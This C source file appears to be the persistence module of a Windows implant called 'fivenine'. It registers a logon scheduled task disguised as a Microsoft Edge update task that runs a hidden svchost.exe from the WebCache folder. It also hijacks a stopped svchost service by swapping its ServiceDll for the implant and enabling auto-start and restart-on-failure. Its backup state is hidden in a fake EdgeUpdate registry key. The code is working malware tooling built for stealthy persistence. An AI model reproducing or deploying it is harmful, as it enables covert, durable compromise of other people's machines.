#include "fivenine.h"

#include <windows.h>
#include <winreg.h>
#include <shlobj.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define FVN_TASK_NAME "MicrosoftEdgeUpdateTaskMachineCore"
#define FVN_BACKUP_KEY                           \
    "SOFTWARE\\Microsoft\\EdgeUpdate\\Clients\\" \
    "{8A69D345-D564-463C-AFF1-A69D9E530F96}"

enum {
    FVN_REG_SUBKEY_MAX = 512,
    FVN_CMD_MAX = 2048,
    FVN_WAIT_MS = 500,
    FVN_WAIT_START_ATTEMPTS = 30,
    FVN_WAIT_STOP_ATTEMPTS = 20,
    FVN_SCHTASKS_TIMEOUT_MS = 5000,
    FVN_FAILURE_RESET_PERIOD = 86400,
    FVN_FAILURE_DELAY_MS = 5000
};

typedef struct fvn_candidate_s {
    char name[FIVENINE_NAME_MAX];
    char dll[FIVENINE_DLL_PATH_MAX];
    DWORD dll_type;
    DWORD start_type;
} fvn_candidate_s;

static const char *const FVN_BLOCKLIST[] = {"wuauserv",
                                            "BITS",
                                            "Themes",
                                            "EventLog",
                                            "Schedule",
                                            "DcomLaunch",
                                            "RpcSs",
                                            "RpcEptMapper",
                                            "Dhcp",
                                            "Dnscache",
                                            "LanmanServer",
                                            "LanmanWorkstation",
                                            "Netman",
                                            "NlaSvc",
                                            "WinDefend",
                                            "SecurityHealthService",
                                            "mpssvc",
                                            "WlanSvc",
                                            "ShellHWDetection",
                                            "AudioEndpointBuilder",
                                            "Audiosrv",
                                            "CryptSvc",
                                            "DeviceInstall",
                                            "DsmSvc",
                                            "gpsvc",
                                            "iphlpsvc",
                                            "lmhosts",
                                            "netprofm",
                                            "nsi",
                                            "PlugPlay",
                                            "Power",
                                            "ProfSvc",
                                            "SamSs",
                                            "SENS",
                                            "Spooler",
                                            "SysMain",
                                            "UserManager",
                                            "W32Time",
                                            "Winmgmt",
                                            "WpnService",
                                            "AppXSvc",
                                            "StateRepository",
                                            "CDPSvc",
                                            "WSearch",
                                            "Wecsvc",
                                            "FontCache",
                                            "TermService",
                                            "BrokerInfrastructure",
                                            "CoreMessagingRegistrar",
                                            "LSM",
                                            "StorSvc",
                                            "TimeBrokerSvc",
                                            "TokenBroker",
                                            "WdiServiceHost",
                                            "WdiSystemHost",
                                            "WinHttpAutoProxySvc",
                                            "WudfSvc",
                                            "MapsBroker",
                                            "UsoSvc",
                                            "hidserv",
                                            "bthserv",
                                            "BFE",
                                            "KeyIso",
                                            "MSiSCSI",
                                            "VSS",
                                            "SessionEnv",
                                            "seclogon",
                                            "TapiSrv",
                                            "Appinfo",
                                            "CscService",
                                            "Netlogon",
                                            "wmiApSrv",
                                            "RasMan",
                                            "WbioSrvc",
                                            "TrkWks",
                                            "DusmSvc",
                                            "EventSystem",
                                            "OneSyncSvc",
                                            "WpnUserService",
                                            "UmRdpService",
                                            "SstpSvc",
                                            "QWAVE",
                                            NULL};

static void fvn_set_message(char *out, size_t out_len, const char *message) {
    if (out != NULL && out_len > 0U && message != NULL) {
        (void)snprintf(out, out_len, "%s", message);
    }
}

static bool fvn_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

static bool fvn_is_blocked(const char *name) {
    if (name == NULL) {
        return true;
    }

    for (size_t i = 0U; FVN_BLOCKLIST[i] != NULL; i++) {
        if (_stricmp(name, FVN_BLOCKLIST[i]) == 0) {
            return true;
        }
    }

    return false;
}

static bool fvn_contains_ci(const char *haystack, const char *needle) {
    if (haystack == NULL || needle == NULL || needle[0] == '\0') {
        return false;
    }

    const size_t needle_len = strlen(needle);
    for (const char *cursor = haystack; *cursor != '\0'; cursor++) {
        if (_strnicmp(cursor, needle, needle_len) == 0) {
            return true;
        }
    }

    return false;
}

static bool fvn_dll_is_implant(const char *dll, const char *implant_dll) {
    if (dll == NULL || dll[0] == '\0') {
        return false;
    }

    if (implant_dll != NULL && implant_dll[0] != '\0' && _stricmp(dll, implant_dll) == 0) {
        return true;
    }

    return fvn_contains_ci(dll, "\\WebCache\\svchost.dll");
}

static bool fvn_registry_path(char *out, size_t out_len, const char *service) {
    if (out == NULL || out_len == 0U || service == NULL || service[0] == '\0') {
        return false;
    }

    const int written =
        snprintf(out, out_len, "SYSTEM\\CurrentControlSet\\Services\\%s\\Parameters", service);
    return written >= 0 && (size_t)written < out_len;
}

static bool fvn_reg_get_string(HKEY key, const char *value_name, char *out, size_t out_len,
                               DWORD *type_out) {
    if (key == NULL || value_name == NULL || out == NULL || out_len == 0U ||
        out_len > (size_t)MAXDWORD) {
        return false;
    }

    DWORD type = 0;
    DWORD size = (DWORD)out_len;
    const LONG result = RegQueryValueExA(key, value_name, NULL, &type, (LPBYTE)out, &size);
    if (result != ERROR_SUCCESS || size == 0U || (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return false;
    }

    out[out_len - 1U] = '\0';
    if (type_out != NULL) {
        *type_out = type;
    }
    return out[0] != '\0';
}

static bool fvn_reg_set_string(HKEY key, const char *value_name, const char *value, DWORD type) {
    if (key == NULL || value_name == NULL || value == NULL ||
        (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return false;
    }

    const size_t value_len = strlen(value) + 1U;
    if (value_len > (size_t)MAXDWORD) {
        return false;
    }

    return RegSetValueExA(key, value_name, 0, type, (const BYTE *)value, (DWORD)value_len) ==
           ERROR_SUCCESS;
}

static bool fvn_service_read_dll(const char *service, char *dll_out, size_t dll_len,
                                 DWORD *type_out) {
    if (service == NULL || dll_out == NULL || dll_len == 0U) {
        return false;
    }

    char subkey[FVN_REG_SUBKEY_MAX] = {0};
    if (!fvn_registry_path(subkey, sizeof(subkey), service)) {
        return false;
    }

    HKEY key = NULL;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) {
        return false;
    }

    const bool result = fvn_reg_get_string(key, "ServiceDll", dll_out, dll_len, type_out);
    RegCloseKey(key);
    return result;
}

static bool fvn_service_write_dll_typed(const char *service, const char *dll, DWORD type) {
    if (service == NULL || dll == NULL || dll[0] == '\0') {
        return false;
    }

    char subkey[FVN_REG_SUBKEY_MAX] = {0};
    if (!fvn_registry_path(subkey, sizeof(subkey), service)) {
        return false;
    }

    const size_t dll_len = strlen(dll) + 1U;
    if (dll_len > (size_t)MAXDWORD) {
        return false;
    }

    HKEY key = NULL;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, KEY_SET_VALUE, &key) != ERROR_SUCCESS) {
        return false;
    }

    const LONG result =
        RegSetValueExA(key, "ServiceDll", 0, type, (const BYTE *)dll, (DWORD)dll_len);
    RegCloseKey(key);
    return result == ERROR_SUCCESS;
}

static bool fvn_service_write_dll(const char *service, const char *dll) {
    return fvn_service_write_dll_typed(service, dll, REG_EXPAND_SZ);
}

/* Backup lives in an EdgeUpdate-like key readable by admin and SYSTEM. */
static bool fvn_backup_save(const fvn_candidate_s *candidate) {
    if (candidate == NULL) {
        return false;
    }

    HKEY key = NULL;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, FVN_BACKUP_KEY, 0, NULL, 0, KEY_SET_VALUE, NULL, &key,
                        NULL) != ERROR_SUCCESS) {
        return false;
    }

    bool ok = fvn_reg_set_string(key, "SvcName", candidate->name, REG_SZ);
    if (ok) {
        ok = RegSetValueExA(key, "OrigStart", 0, REG_DWORD, (const BYTE *)&candidate->start_type,
                            sizeof(candidate->start_type)) == ERROR_SUCCESS;
    }
    if (ok) {
        ok = fvn_reg_set_string(key, "OrigDll", candidate->dll, candidate->dll_type);
    }

    RegCloseKey(key);
    return ok;
}

static bool fvn_backup_load(char *service_out, size_t service_len, char *dll_out, size_t dll_len,
                            DWORD *start_out, DWORD *type_out) {
    if (service_out == NULL || dll_out == NULL || start_out == NULL || type_out == NULL ||
        service_len == 0U || dll_len == 0U) {
        return false;
    }

    HKEY key = NULL;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, FVN_BACKUP_KEY, 0, KEY_QUERY_VALUE, &key) !=
        ERROR_SUCCESS) {
        return false;
    }

    bool ok = fvn_reg_get_string(key, "SvcName", service_out, service_len, NULL);
    if (ok) {
        ok = fvn_reg_get_string(key, "OrigDll", dll_out, dll_len, type_out);
    }
    if (ok) {
        DWORD size = (DWORD)sizeof(*start_out);
        ok = RegQueryValueExA(key, "OrigStart", NULL, NULL, (LPBYTE)start_out, &size) ==
             ERROR_SUCCESS;
    }

    RegCloseKey(key);
    return ok;
}

static bool fvn_backup_delete(void) {
    const LONG result = RegDeleteKeyA(HKEY_LOCAL_MACHINE, FVN_BACKUP_KEY);
    return result == ERROR_SUCCESS || result == ERROR_FILE_NOT_FOUND;
}

static bool fvn_enum_services(SC_HANDLE scm, ENUM_SERVICE_STATUS_PROCESSA **services_out,
                              DWORD *count_out) {
    if (scm == NULL || services_out == NULL || count_out == NULL) {
        return false;
    }

    const DWORD service_type = (DWORD)(SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS);
    DWORD needed = 0;
    DWORD returned = 0;
    (void)EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO, service_type, SERVICE_STATE_ALL, NULL, 0,
                                &needed, &returned, NULL, NULL);
    if (needed == 0U) {
        return false;
    }

    ENUM_SERVICE_STATUS_PROCESSA *services = (ENUM_SERVICE_STATUS_PROCESSA *)malloc((size_t)needed);
    if (services == NULL) {
        return false;
    }

    if (!EnumServicesStatusExA(scm, SC_ENUM_PROCESS_INFO, service_type, SERVICE_STATE_ALL,
                               (LPBYTE)services, needed, &needed, &returned, NULL, NULL)) {
        free(services);
        return false;
    }

    *services_out = services;
    *count_out = returned;
    return true;
}

static bool fvn_query_config(SC_HANDLE service, QUERY_SERVICE_CONFIGA **config_out) {
    if (service == NULL || config_out == NULL) {
        return false;
    }

    DWORD needed = 0;
    (void)QueryServiceConfigA(service, NULL, 0, &needed);
    if (needed == 0U) {
        return false;
    }

    QUERY_SERVICE_CONFIGA *config = (QUERY_SERVICE_CONFIGA *)malloc((size_t)needed);
    if (config == NULL) {
        return false;
    }

    if (!QueryServiceConfigA(service, config, needed, &needed)) {
        free(config);
        return false;
    }

    *config_out = config;
    return true;
}

static bool fvn_candidate_from_service(SC_HANDLE scm, const char *service_name, bool require_auto,
                                       const char *implant_dll, fvn_candidate_s *candidate) {
    if (scm == NULL || service_name == NULL || candidate == NULL) {
        return false;
    }

    SC_HANDLE service = OpenServiceA(scm, service_name, SERVICE_QUERY_CONFIG);
    if (service == NULL) {
        return false;
    }

    QUERY_SERVICE_CONFIGA *config = NULL;
    bool ok = false;

    if (!fvn_query_config(service, &config)) {
        goto cleanup;
    }
    if (config->dwStartType == SERVICE_DISABLED ||
        (require_auto && config->dwStartType != SERVICE_AUTO_START) ||
        config->lpBinaryPathName == NULL ||
        strstr(config->lpBinaryPathName, "svchost.exe") == NULL) {
        goto cleanup;
    }
    if (!fvn_service_read_dll(service_name, candidate->dll, sizeof(candidate->dll),
                              &candidate->dll_type)) {
        goto cleanup;
    }
    if (fvn_dll_is_implant(candidate->dll, implant_dll)) {
        goto cleanup;
    }
    if (!fvn_copy_string(candidate->name, sizeof(candidate->name), service_name)) {
        goto cleanup;
    }

    candidate->start_type = config->dwStartType;
    ok = true;

cleanup:
    free(config);
    CloseServiceHandle(service);
    return ok;
}

/* Only stopped svchost services with an existing ServiceDll are eligible. */
static bool fvn_find_candidate(SC_HANDLE scm, bool require_auto, const char *implant_dll,
                               fvn_candidate_s *candidate) {
    if (scm == NULL || candidate == NULL) {
        return false;
    }

    ENUM_SERVICE_STATUS_PROCESSA *services = NULL;
    DWORD count = 0;
    if (!fvn_enum_services(scm, &services, &count)) {
        return false;
    }

    bool found = false;
    for (DWORD i = 0U; i < count; i++) {
        const char *name = services[i].lpServiceName;
        if (services[i].ServiceStatusProcess.dwCurrentState != SERVICE_STOPPED) {
            continue;
        }
        if (fvn_is_blocked(name)) {
            continue;
        }
        if (fvn_candidate_from_service(scm, name, require_auto, implant_dll, candidate)) {
            found = true;
            break;
        }
    }

    free(services);
    return found;
}

static bool fvn_set_start_type(SC_HANDLE service, DWORD start_type) {
    if (service == NULL) {
        return false;
    }

    return ChangeServiceConfigA(service, SERVICE_NO_CHANGE, start_type, SERVICE_NO_CHANGE, NULL,
                                NULL, NULL, NULL, NULL, NULL, NULL) != 0;
}

static bool fvn_set_failure_restart(SC_HANDLE service, bool enable) {
    if (service == NULL) {
        return false;
    }

    SERVICE_FAILURE_ACTIONSA actions = {0};
    SC_ACTION action = {0};
    actions.cActions = 1U;
    actions.lpsaActions = &action;

    if (enable) {
        action.Type = SC_ACTION_RESTART;
        action.Delay = (DWORD)FVN_FAILURE_DELAY_MS;
        actions.dwResetPeriod = (DWORD)FVN_FAILURE_RESET_PERIOD;
    } else {
        action.Type = SC_ACTION_NONE;
    }

    return ChangeServiceConfig2A(service, SERVICE_CONFIG_FAILURE_ACTIONS, &actions) != 0;
}

static bool fvn_wait_state(SC_HANDLE service, DWORD desired, int attempts) {
    if (service == NULL || attempts <= 0) {
        return false;
    }

    for (int attempt = 0; attempt < attempts; attempt++) {
        SERVICE_STATUS status = {0};
        if (QueryServiceStatus(service, &status) && status.dwCurrentState == desired) {
            return true;
        }
        if (status.dwCurrentState == SERVICE_STOPPED && desired != SERVICE_STOPPED) {
            return false;
        }
        Sleep((DWORD)FVN_WAIT_MS);
    }

    return false;
}

static bool fvn_start_service(SC_HANDLE service) {
    if (service == NULL) {
        return false;
    }

    if (StartServiceA(service, 0, NULL)) {
        return fvn_wait_state(service, SERVICE_RUNNING, FVN_WAIT_START_ATTEMPTS);
    }

    if (GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
        return fvn_wait_state(service, SERVICE_RUNNING, FVN_WAIT_START_ATTEMPTS);
    }

    return false;
}

static bool fvn_stop_service(SC_HANDLE service) {
    if (service == NULL) {
        return false;
    }

    SERVICE_STATUS status = {0};
    if (!ControlService(service, (DWORD)SERVICE_CONTROL_STOP, &status)) {
        return false;
    }

    return fvn_wait_state(service, SERVICE_STOPPED, FVN_WAIT_STOP_ATTEMPTS);
}

/* Full mode: save state, hijack ServiceDll, set auto-start/restart, start. */
static fivenine_status_e fvn_apply_full_hijack(SC_HANDLE scm, const fvn_candidate_s *candidate,
                                               const char *dll_path) {
    if (scm == NULL || candidate == NULL || dll_path == NULL) {
        return FIVENINE_ERR_PARAM;
    }

    if (!fvn_backup_save(candidate)) {
        return FIVENINE_ERR_BACKUP;
    }

    if (!fvn_service_write_dll(candidate->name, dll_path)) {
        (void)fvn_backup_delete();
        return FIVENINE_ERR_MODIFY;
    }

    SC_HANDLE service = OpenServiceA(scm, candidate->name,
                                     SERVICE_CHANGE_CONFIG | SERVICE_START | SERVICE_QUERY_STATUS);
    if (service == NULL) {
        (void)fvn_backup_delete();
        return FIVENINE_ERR_MODIFY;
    }

    fivenine_status_e status = FIVENINE_OK;
    if (!fvn_set_start_type(service, (DWORD)SERVICE_AUTO_START) ||
        !fvn_set_failure_restart(service, true) || !fvn_start_service(service)) {
        status = FIVENINE_ERR_START;
    }

    CloseServiceHandle(service);
    return status;
}

/*
 * Restore before stopping: the service may host this payload thread, which
 * must already have written the restored registry state.
 */
static fivenine_status_e fvn_restore_full(SC_HANDLE service, const char *service_name,
                                          const char *original_dll, DWORD original_type,
                                          DWORD original_start) {
    if (service == NULL || service_name == NULL || original_dll == NULL) {
        return FIVENINE_ERR_PARAM;
    }

    if (!fvn_set_start_type(service, original_start)) {
        return FIVENINE_ERR_MODIFY;
    }

    (void)fvn_set_failure_restart(service, false);

    if (!fvn_service_write_dll_typed(service_name, original_dll, original_type)) {
        return FIVENINE_ERR_MODIFY;
    }
    if (!fvn_backup_delete()) {
        return FIVENINE_ERR_MODIFY;
    }

    (void)fvn_stop_service(service);
    return FIVENINE_OK;
}

static bool fvn_run_process(char *command, bool wait, DWORD *exit_code) {
    if (command == NULL) {
        return false;
    }

    STARTUPINFOA startup = {0};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION process = {0};
    if (!CreateProcessA(NULL, command, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &startup,
                        &process)) {
        return false;
    }

    if (wait) {
        (void)WaitForSingleObject(process.hProcess, (DWORD)FVN_SCHTASKS_TIMEOUT_MS);
    }

    bool ok = true;
    if (exit_code != NULL) {
        ok = GetExitCodeProcess(process.hProcess, exit_code) != 0;
    }

    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return ok;
}

void fivenine_ctx_init(fivenine_ctx_s *ctx) {
    if (ctx == NULL) {
        return;
    }

    memset(ctx, 0, sizeof(*ctx));
    ctx->original_dll_type = (uint32_t)REG_EXPAND_SZ;
}

bool fivenine_has_elevated_rights(void) {
    if (IsUserAnAdmin()) {
        return true;
    }

    HANDLE token = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }

    TOKEN_ELEVATION elevation = {0};
    DWORD length = 0;
    const BOOL ok =
        GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &length);
    CloseHandle(token);
    return ok != 0 && elevation.TokenIsElevated != 0;
}

fivenine_status_e fivenine_install(void) {
    char local_appdata[MAX_PATH] = {0};
    if (GetEnvironmentVariableA("LOCALAPPDATA", local_appdata, (DWORD)sizeof(local_appdata)) ==
        0U) {
        return FIVENINE_ERR_IO;
    }

    char hidden_exe[FIVENINE_DLL_PATH_MAX + 64] = {0};
    const int exe_written =
        snprintf(hidden_exe, sizeof(hidden_exe), "%s\\Microsoft\\Windows\\WebCache\\svchost.exe",
                 local_appdata);
    if (exe_written < 0 || (size_t)exe_written >= sizeof(hidden_exe)) {
        return FIVENINE_ERR_PARAM;
    }

    char command[FVN_CMD_MAX] = {0};
    const int command_written =
        snprintf(command, sizeof(command),
                 "cmd.exe /c schtasks /create /tn \"%s\" /tr \"\\\"%s\\\"\" "
                 "/sc onlogon /f",
                 FVN_TASK_NAME, hidden_exe);
    if (command_written < 0 || (size_t)command_written >= sizeof(command)) {
        return FIVENINE_ERR_PARAM;
    }

    DWORD exit_code = 1U;
    if (!fvn_run_process(command, true, &exit_code)) {
        return FIVENINE_ERR_IO;
    }

    return exit_code == 0U ? FIVENINE_OK : FIVENINE_ERR_MODIFY;
}

fivenine_status_e fivenine_uninstall(void) {
    char command[FVN_CMD_MAX] = {0};
    const int written = snprintf(command, sizeof(command),
                                 "cmd.exe /c schtasks /delete /tn \"%s\" /f", FVN_TASK_NAME);
    if (written < 0 || (size_t)written >= sizeof(command)) {
        return FIVENINE_ERR_PARAM;
    }

    DWORD exit_code = 1U;
    if (!fvn_run_process(command, true, &exit_code)) {
        return FIVENINE_ERR_IO;
    }

    return exit_code == 0U ? FIVENINE_OK : FIVENINE_ERR_MODIFY;
}

bool fivenine_is_installed(void) {
    char command[FVN_CMD_MAX] = {0};
    const int written = snprintf(command, sizeof(command),
                                 "cmd.exe /c schtasks /query /tn \"%s\" > nul 2>&1", FVN_TASK_NAME);
    if (written < 0 || (size_t)written >= sizeof(command)) {
        return false;
    }

    DWORD exit_code = 1U;
    if (!fvn_run_process(command, true, &exit_code)) {
        return false;
    }

    return exit_code == 0U;
}

static bool fvn_open_scm(DWORD access, SC_HANDLE *scm_out, char *info_out, size_t info_len) {
    if (scm_out == NULL) {
        return false;
    }

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, access);
    if (scm == NULL) {
        if (info_out != NULL && info_len > 0U) {
            (void)snprintf(info_out, info_len, "OpenSCManager failed (err=%lu)", GetLastError());
        }
        return false;
    }

    *scm_out = scm;
    return true;
}

static SC_HANDLE fvn_open_restore_service(SC_HANDLE scm, const char *service_name, char *info_out,
                                          size_t info_len) {
    if (scm == NULL || service_name == NULL) {
        return NULL;
    }

    SC_HANDLE service = OpenServiceA(scm, service_name,
                                     SERVICE_STOP | SERVICE_QUERY_STATUS | SERVICE_CHANGE_CONFIG);
    if (service == NULL && info_out != NULL && info_len > 0U) {
        (void)snprintf(info_out, info_len,
                       "svc=%s OpenService failed (err=%lu), backup "
                       "preserved",
                       service_name, GetLastError());
    }

    return service;
}

static bool fvn_store_min_state(fivenine_ctx_s *ctx, const fvn_candidate_s *candidate) {
    if (ctx == NULL || candidate == NULL) {
        return false;
    }

    if (!fvn_copy_string(ctx->service_name, sizeof(ctx->service_name), candidate->name) ||
        !fvn_copy_string(ctx->original_dll, sizeof(ctx->original_dll), candidate->dll)) {
        return false;
    }

    ctx->original_dll_type = (uint32_t)candidate->dll_type;
    return true;
}

static void fvn_report_restore(char *info_out, size_t info_len, const char *service_name,
                               fivenine_status_e status) {
    if (info_out == NULL || info_len == 0U || service_name == NULL) {
        return;
    }

    if (status == FIVENINE_OK) {
        (void)snprintf(info_out, info_len, "svc=%s restored (ServiceDll + original start type)",
                       service_name);
    } else {
        (void)snprintf(info_out, info_len, "svc=%s restore failed (backup preserved)",
                       service_name);
    }
}

fivenine_status_e fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len) {
    if (dll_path == NULL || dll_path[0] == '\0') {
        fvn_set_message(info_out, info_len, "invalid DLL path");
        return FIVENINE_ERR_PARAM;
    }
    if (!fivenine_has_elevated_rights()) {
        fvn_set_message(info_out, info_len, "admin rights required");
        return FIVENINE_ERR_NOT_ADMIN;
    }

    SC_HANDLE scm = NULL;
    if (!fvn_open_scm((DWORD)SC_MANAGER_ENUMERATE_SERVICE, &scm, info_out, info_len)) {
        return FIVENINE_ERR_NO_SCM;
    }

    fvn_candidate_s candidate = {0};
    if (!fvn_find_candidate(scm, false, dll_path, &candidate)) {
        CloseServiceHandle(scm);
        fvn_set_message(info_out, info_len,
                        "no eligible svchost service found (stopped + "
                        "ServiceDll)");
        return FIVENINE_ERR_NO_CANDIDAT;
    }

    const fivenine_status_e status = fvn_apply_full_hijack(scm, &candidate, dll_path);
    CloseServiceHandle(scm);

    if (info_out != NULL && info_len > 0U) {
        if (status == FIVENINE_OK) {
            (void)snprintf(info_out, info_len,
                           "svc=%s hijacked: ServiceDll->implant, auto-start, "
                           "restart-on-failure enabled",
                           candidate.name);
        } else {
            (void)snprintf(info_out, info_len, "svc=%s hijacked but start failed (err=%lu)",
                           candidate.name, GetLastError());
        }
    }

    return status;
}

fivenine_status_e fivenine_svc_uninstall(char *info_out, size_t info_len) {
    if (!fivenine_has_elevated_rights()) {
        fvn_set_message(info_out, info_len, "admin rights required");
        return FIVENINE_ERR_NOT_ADMIN;
    }

    char service_name[FIVENINE_NAME_MAX] = {0};
    char original_dll[FIVENINE_DLL_PATH_MAX] = {0};
    DWORD original_type = REG_EXPAND_SZ;
    DWORD original_start = SERVICE_DEMAND_START;

    if (!fvn_backup_load(service_name, sizeof(service_name), original_dll, sizeof(original_dll),
                         &original_start, &original_type)) {
        fvn_set_message(info_out, info_len, "no service backup found");
        return FIVENINE_ERR_NO_STATE;
    }

    SC_HANDLE scm = NULL;
    if (!fvn_open_scm((DWORD)SC_MANAGER_CONNECT, &scm, info_out, info_len)) {
        return FIVENINE_ERR_NO_SCM;
    }

    SC_HANDLE service = fvn_open_restore_service(scm, service_name, info_out, info_len);
    if (service == NULL) {
        CloseServiceHandle(scm);
        return FIVENINE_ERR_MODIFY;
    }

    const fivenine_status_e status =
        fvn_restore_full(service, service_name, original_dll, original_type, original_start);
    CloseServiceHandle(service);
    CloseServiceHandle(scm);

    fvn_report_restore(info_out, info_len, service_name, status);
    return status;
}

/* MIN mode: one ServiceDll write; original state stays in session memory. */
fivenine_status_e fivenine_min_svc_install(fivenine_ctx_s *ctx, const char *dll_path,
                                           char *info_out, size_t info_len) {
    if (ctx == NULL || dll_path == NULL || dll_path[0] == '\0') {
        fvn_set_message(info_out, info_len, "invalid parameter");
        return FIVENINE_ERR_PARAM;
    }
    if (!fivenine_has_elevated_rights()) {
        fvn_set_message(info_out, info_len, "admin/SYSTEM required (no runas)");
        return FIVENINE_ERR_NOT_ADMIN;
    }
    if (ctx->service_name[0] != '\0') {
        if (info_out != NULL && info_len > 0U) {
            (void)snprintf(info_out, info_len,
                           "already installed in this session (svc=%s), run "
                           "the MIN uninstall command first",
                           ctx->service_name);
        }
        return FIVENINE_OK;
    }

    SC_HANDLE scm = NULL;
    if (!fvn_open_scm((DWORD)SC_MANAGER_ENUMERATE_SERVICE, &scm, info_out, info_len)) {
        return FIVENINE_ERR_NO_SCM;
    }

    fvn_candidate_s candidate = {0};
    if (!fvn_find_candidate(scm, true, dll_path, &candidate)) {
        CloseServiceHandle(scm);
        fvn_set_message(info_out, info_len,
                        "no eligible svchost service found (stopped + "
                        "AUTO_START + ServiceDll)");
        return FIVENINE_ERR_NO_CANDIDAT;
    }

    if (!fvn_service_write_dll_typed(candidate.name, dll_path, REG_EXPAND_SZ)) {
        CloseServiceHandle(scm);
        if (info_out != NULL && info_len > 0U) {
            (void)snprintf(info_out, info_len, "ServiceDll replacement failed (err=%lu)",
                           GetLastError());
        }
        return FIVENINE_ERR_MODIFY;
    }

    if (!fvn_store_min_state(ctx, &candidate)) {
        CloseServiceHandle(scm);
        fvn_set_message(info_out, info_len, "session state too long");
        return FIVENINE_ERR_PARAM;
    }

    CloseServiceHandle(scm);
    if (info_out != NULL && info_len > 0U) {
        (void)snprintf(info_out, info_len,
                       "svc=%s ServiceDll->implant (one write, already "
                       "AUTO_START, no runas/schtasks/backup/restart)",
                       candidate.name);
    }
    return FIVENINE_OK;
}

fivenine_status_e fivenine_min_svc_uninstall(fivenine_ctx_s *ctx, char *info_out, size_t info_len) {
    if (ctx == NULL) {
        fvn_set_message(info_out, info_len, "invalid parameter");
        return FIVENINE_ERR_PARAM;
    }
    if (!fivenine_has_elevated_rights()) {
        fvn_set_message(info_out, info_len, "admin/SYSTEM required (no runas)");
        return FIVENINE_ERR_NOT_ADMIN;
    }
    if (ctx->service_name[0] == '\0' || ctx->original_dll[0] == '\0') {
        fvn_set_message(info_out, info_len,
                        "no original state in memory (different session?) -> "
                        "restore from snapshot manually");
        return FIVENINE_ERR_NO_STATE;
    }

    if (!fvn_service_write_dll_typed(ctx->service_name, ctx->original_dll,
                                     (DWORD)ctx->original_dll_type)) {
        if (info_out != NULL && info_len > 0U) {
            (void)snprintf(info_out, info_len, "svc=%s ServiceDll restore failed",
                           ctx->service_name);
        }
        return FIVENINE_ERR_MODIFY;
    }

    if (info_out != NULL && info_len > 0U) {
        (void)snprintf(info_out, info_len, "svc=%s ServiceDll restored (ok)", ctx->service_name);
    }
    fivenine_ctx_init(ctx);
    return FIVENINE_OK;
}
